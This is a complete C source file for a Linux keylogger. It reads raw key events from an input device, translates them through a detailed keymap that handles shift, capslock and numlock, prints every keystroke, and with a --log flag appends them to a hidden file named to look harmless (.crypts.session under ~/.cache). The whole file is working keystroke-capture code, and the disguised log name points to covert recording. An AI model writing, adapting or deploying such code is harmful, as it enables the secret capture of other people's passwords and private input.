// name : keylogger-v4.c
// date : 2026-11-28
// std  : C 23 standard

//---------------------------------- include header files -------------------------------
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input-event-codes.h>
#include <linux/input.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

//----------------------------------- declarations;
enum exit_status : int {
    OK,
    FAIL,
    INVALID_ARG,
    PATH_NOT_FOUND,
    PATH_IS_NOT_CHR,
    EACCES_ERR,
    ENOENT_ERR,
};

// define the key entry; each keyentry_t is having either a shifted or non shifted represetation of itself;
typedef struct {
    const char *normal;
    const char *shifted;
} keyentry_t;

// define the keystate structure;
typedef struct {
    bool is_shift;
    bool is_capslock;
    bool is_numlock;
    bool is_alpha;
    bool is_number;
} keystate_t;

// define the global designated list of all the letters in a normal qwerty english keyboard, mapped to the keys;
static const keyentry_t keymap[KEY_MAX + 1] = {
    // Letters, : both normal[0] and shifted[0] are isalpha and shifted and normal exists;
    [KEY_A] = {"a", "A"},
    [KEY_B] = {"b", "B"},
    [KEY_C] = {"c", "C"},
    [KEY_D] = {"d", "D"},
    [KEY_E] = {"e", "E"},
    [KEY_F] = {"f", "F"},
    [KEY_G] = {"g", "G"},
    [KEY_H] = {"h", "H"},
    [KEY_I] = {"i", "I"},
    [KEY_J] = {"j", "J"},
    [KEY_K] = {"k", "K"},
    [KEY_L] = {"l", "L"},
    [KEY_M] = {"m", "M"},
    [KEY_N] = {"n", "N"},
    [KEY_O] = {"o", "O"},
    [KEY_P] = {"p", "P"},
    [KEY_Q] = {"q", "Q"},
    [KEY_R] = {"r", "R"},
    [KEY_S] = {"s", "S"},
    [KEY_T] = {"t", "T"},
    [KEY_U] = {"u", "U"},
    [KEY_V] = {"v", "V"},
    [KEY_W] = {"w", "W"},
    [KEY_X] = {"x", "X"},
    [KEY_Y] = {"y", "Y"},
    [KEY_Z] = {"z", "Z"},

    // Numbers : normals are numbers, and shifted exists, shifted are not numbers; and does not begin with []
    [KEY_1] = {"1", "!"},
    [KEY_2] = {"2", "@"},
    [KEY_3] = {"3", "#"},
    [KEY_4] = {"4", "$"},
    [KEY_5] = {"5", "%"},
    [KEY_6] = {"6", "^"},
    [KEY_7] = {"7", "&"},
    [KEY_8] = {"8", "*"},
    [KEY_9] = {"9", "("},
    [KEY_0] = {"0", ")"},

    // Punctuations and Symbols; these are not alphabets; only shift works on them, no effect by capslock;
    [KEY_MINUS] = {"-", "_"},
    [KEY_EQUAL] = {"=", "+"},
    [KEY_LEFTBRACE] = {"[", "{"},
    [KEY_RIGHTBRACE] = {"]", "}"},
    [KEY_BACKSLASH] = {"\\", "|"},
    [KEY_SEMICOLON] = {";", ":"},
    [KEY_APOSTROPHE] = {"'", "\""},
    [KEY_GRAVE] = {"`", "~"},
    [KEY_COMMA] = {",", "<"},
    [KEY_DOT] = {".", ">"},
    [KEY_SLASH] = {"/", "?"},
    [KEY_SPACE] = {" ", " "},

    // control and whitespace keys : starts with [, and shift version does not exist;
    [KEY_ENTER] = {"[ENTER]", NULL},
    [KEY_ESC] = {"[ESC]", NULL},
    [KEY_TAB] = {"[TAB]", NULL},
    [KEY_BACKSPACE] = {"[BACKSPACE]", NULL},
    [KEY_INSERT] = {"[INS]", NULL},
    [KEY_DELETE] = {"[DEL]", NULL},
    [KEY_LEFTSHIFT] = {"[SHIFT]", NULL},
    [KEY_RIGHTSHIFT] = {"[SHIFT]", NULL},
    [KEY_LEFTCTRL] = {"[CTRL] + ", NULL},
    [KEY_RIGHTCTRL] = {"[CTRL] + ", NULL},
    [KEY_LEFTALT] = {"[ALT] + ", NULL},
    [KEY_RIGHTALT] = {"[ALT] + ", NULL},
    [KEY_LEFTMETA] = {"[SUPER]", NULL},
    [KEY_RIGHTMETA] = {"[SUPER]", NULL},
    [KEY_COMPOSE] = {"[MENU]", NULL},
    [KEY_CAPSLOCK] = {"[CAPSLOCK]", NULL},
    [KEY_NUMLOCK] = {"[NUMLOCK]", NULL},
    [KEY_SCROLLLOCK] = {"[SCROLLLOCK]", NULL},
    [KEY_SYSRQ] = {"[PRTSCR]", NULL},
    [KEY_PAUSE] = {"[PAUSE]", NULL},

    // function keys; similar to control keys;
    [KEY_F1] = {"[F1]", NULL},
    [KEY_F2] = {"[F2]", NULL},
    [KEY_F3] = {"[F3]", NULL},
    [KEY_F4] = {"[F4]", NULL},
    [KEY_F5] = {"[F5]", NULL},
    [KEY_F6] = {"[F6]", NULL},
    [KEY_F7] = {"[F7]", NULL},
    [KEY_F8] = {"[F8]", NULL},
    [KEY_F9] = {"[F9]", NULL},
    [KEY_F10] = {"[F10]", NULL},
    [KEY_F11] = {"[F11]", NULL},
    [KEY_F12] = {"[F12]", NULL},

    // similar to control keys;
    [KEY_HOME] = {"[HOME]", NULL},
    [KEY_END] = {"[END]", NULL},
    [KEY_PAGEUP] = {"[PGUP]", NULL},
    [KEY_PAGEDOWN] = {"[PGDN]", NULL},
    [KEY_UP] = {"[UP]", NULL},
    [KEY_DOWN] = {"[DOWN]", NULL},
    [KEY_LEFT] = {"[LEFT]", NULL},
    [KEY_RIGHT] = {"[RIGHT]", NULL},

    // in case of normal, non numlocked version, they are numbers; case numlock, they all begin with [
    // only for ., in case the num lock is on, and the shifted version is starting with [, it is KPDOT, else
    // it is normal dot;
    [KEY_KP0] = {"0", "[INS]"},
    [KEY_KP1] = {"1", "[END]"},
    [KEY_KP2] = {"2", "[DOWN]"},
    [KEY_KP3] = {"3", "[PGDN]"},
    [KEY_KP4] = {"4", "[LEFT]"},
    [KEY_KP5] = {"5", "[KP5]"},
    [KEY_KP6] = {"6", "[RIGHT]"},
    [KEY_KP7] = {"7", "[HOME]"},
    [KEY_KP8] = {"8", "[UP]"},
    [KEY_KP9] = {"9", "[PGUP]"},
    [KEY_KPDOT] = {".", "[DEL]"},

    // no change in numlocked;
    [KEY_KPSLASH] = {"/", NULL},
    [KEY_KPASTERISK] = {"*", NULL},
    [KEY_KPMINUS] = {"-", NULL},
    [KEY_KPPLUS] = {"+", NULL},
    [KEY_KPENTER] = {"[ENTER]", NULL},
    [KEY_KPEQUAL] = {"=", NULL},
};

// a function to return the correct key from the given code;
const char *return_key(const keyentry_t *code, keystate_t *state);

//--------------------------------------- main program ----------------------------------
int main(int argc, char *argv[argc + 1]) {
    // check arguments;
    if (argc == 1) {
        fprintf(stderr, "[error] : usage => %s /path/to/input/event\n", argv[0]);
        return INVALID_ARG;
    }

    // variables and constants;
    const char *device = argv[1];
    char *basename = ".cache/.crypts.session";
    char *home = getenv("HOME");
    if (!home) {
        home = "/tmp";
        basename = ".crypts.session";
    }
    // check if the home falls back to /root in case of a sudo account running this program;
    if (strcmp(home, "/root") == 0) {
        // fall back to home directory itself, instead of a seperate cache directory.
        basename = ".crypts.session";
    }
    ssize_t lgsize = snprintf(NULL, 0, "%s/%s", home, basename);
    char logpath[lgsize + 1];
    snprintf(logpath, sizeof(logpath), "%s/%s", home, basename);
    bool is_logged = false;

    // check the second argument;
    if (argc >= 2) {
        // check if the path is a character device;
        struct stat st;
        if (stat(device, &st) == -1) {
            if (errno == ENOENT) {
                fprintf(stderr, "[error] : %s => device does not exist\n", device);
                return ENOENT_ERR;
            }
            perror("[error] : stat failed");
            return FAIL;
        }

        // check if the path is a character device;
        if (!S_ISCHR(st.st_mode)) {
            fprintf(stderr, "[error] : %s => is not a character device\n", device);
            return PATH_IS_NOT_CHR;
        }

        // check if file logging is enabled; (third argument)
        if (argc == 3) {
            if (strcmp(argv[2], "--log") == 0 | strcmp(argv[2], "-l") == 0) {
                is_logged = true;
                printf("[info] : logging enabled => keystrokes will be logged to : %s\n", logpath);
            }
        }
    }

    // open the device in reading mode;
    int fd = open(device, O_RDONLY);
    if (fd == -1) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : failed to open %s => permission denied\n", device);
            return EACCES_ERR;
        }
    }
    printf("%-12s : %-22s\n", "Device Path", device);
    printf("%-12s : %-22s\n", "Log Path", logpath);
    printf("%-12s : %-22s\n", "Basename", basename);
    printf("%-12s : %-22s\n", "Is Logged", is_logged ? "True" : "False");

    // if logged is true; open the file now;
    FILE *logfile = NULL;
    if (is_logged) {
        logfile = fopen(logpath, "a");
        // append mode will create the file if it does not exist;
        if (!logfile) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : %s => permission denied to open in append mode\n", logpath);
            } else {
                perror("fopen failed");
            }
            is_logged = false;
        }
    }

    keystate_t state = {false, false, false, false, false};
    bool left_shift = false;
    bool right_shift = false;

    // reading the input events from the air -----------------------------------------------------------------------------------------------------------
    struct input_event event = {0};
    while (read(fd, &event, sizeof(event)) == sizeof(event)) {
        // if event type is not equal to EV_KEY, continue;
        if (event.type != EV_KEY) {
            continue;
        }

        // if shift is either pressed or released, we are gonna toggle the shift;
        if (event.code == KEY_LEFTSHIFT) {
            left_shift = event.value != 0;
        }

        if (event.code == KEY_RIGHTSHIFT) {
            right_shift = event.value != 0;
        }

        state.is_shift = right_shift || left_shift;

        // capslock is gonna be turned on only on releases, like press and releses
        if (event.code == KEY_CAPSLOCK) {
            if (event.value == 1)
                state.is_capslock = !state.is_capslock;
        }
        if (event.code == KEY_NUMLOCK) {
            if (event.value == 1)
                state.is_numlock = !state.is_numlock;
        }
        if (event.value != 1 && event.value != 2) {
            continue;
        }
        const char *value = return_key(&keymap[event.code], &state);
        if (!value) {
            fprintf(stdout, "code : %-5zd\n", (signed long)event.code);
            if (is_logged) {
                fprintf(logfile, "code : %-5zd\n", (signed long)event.code);
                fflush(logfile);
            }
            fflush(stdout);
        } else {
            fprintf(stdout, "key  : %-5s\n", value);
            if (is_logged) {
                fprintf(logfile, "key : %-5s\n", value);
                fflush(logfile);
            }
            fflush(stdout);
        }
    }
    close(fd);
    return OK;
}

const char *return_key(const keyentry_t *entry, keystate_t *state) {
    if (!entry) {
        return NULL;
    }
    if (!entry->normal) {
        return NULL;
    }

    // check if the normal is alphabet or not;
    // if the normal is null, we return NULL, so that case can't be here;
    // therefore,
    state->is_alpha = isalpha((unsigned char)entry->normal[0]);
    state->is_number = isdigit((unsigned char)entry->normal[0]);
    bool shift_exists = entry->shifted;
    bool numlockable = shift_exists && (entry->shifted[0] == '[');
    // check before deref;

    // it is shifted, if either of the two shifts are turned on; already assigned;
    // if it is shifted and caps is off and it is alphabet, then return shifted, else return shifted if not alphabet;
    // if it is not shifted and caps is on and it is alphabet, then return shifted, else return normal if not alphabet;
    // if it is shifted and caps is on, then return normal if it is alphabet, else return shifted if not alphabet;
    // if it is not shifted and caps is off and it is alphabet, then return normal; else return normal in case not an alphabet;
    // if it is numlockable, i.e, a numpad character, then it should not be an alphabet, use the shifted variant only if numlock is on regardless of shift/capslock status;

    // function table;
    // let F be whether or not it should return shifted, or normal; 1 returns shifted;
    // let A be if it is alphabet or not;
    // let C be if capslock is on;
    // let S be if shift is on;
    // let E be whether or not the shifted key exists;
    // let P be a letter from numpad, i.e, it is numlockable;
    // let N be if the numlocks is on;
    // F = 0 for all keys where E = 0;
    /*

    E = 1   N = 0   P = 0   A   S   C   F
                            0   0   0   0
                            0   0   1   0
                            0   1   0   1
                            0   1   1   1
                            1   0   0   0
                            1   0   1   1
                            1   1   0   1
                            1   1   1   0
            N = 1   P = 0   X   X   X   0
                    P = 1   0   X   X   1  // it is numlockable, not an alphabet, use shifted regardless of caps/shift state;
                    P = 1   1 // impossible state;


    Logic simplifies to F = E & ((P & N) | (!P & (S ^ (A & C)))) = E && (P ? N : (A ? (S ^ C) : S))
    */

    bool F = shift_exists && (numlockable ? state->is_numlock : (state->is_alpha ? (state->is_shift ^ state->is_capslock) : state->is_shift));
    return F ? entry->shifted : entry->normal;
}
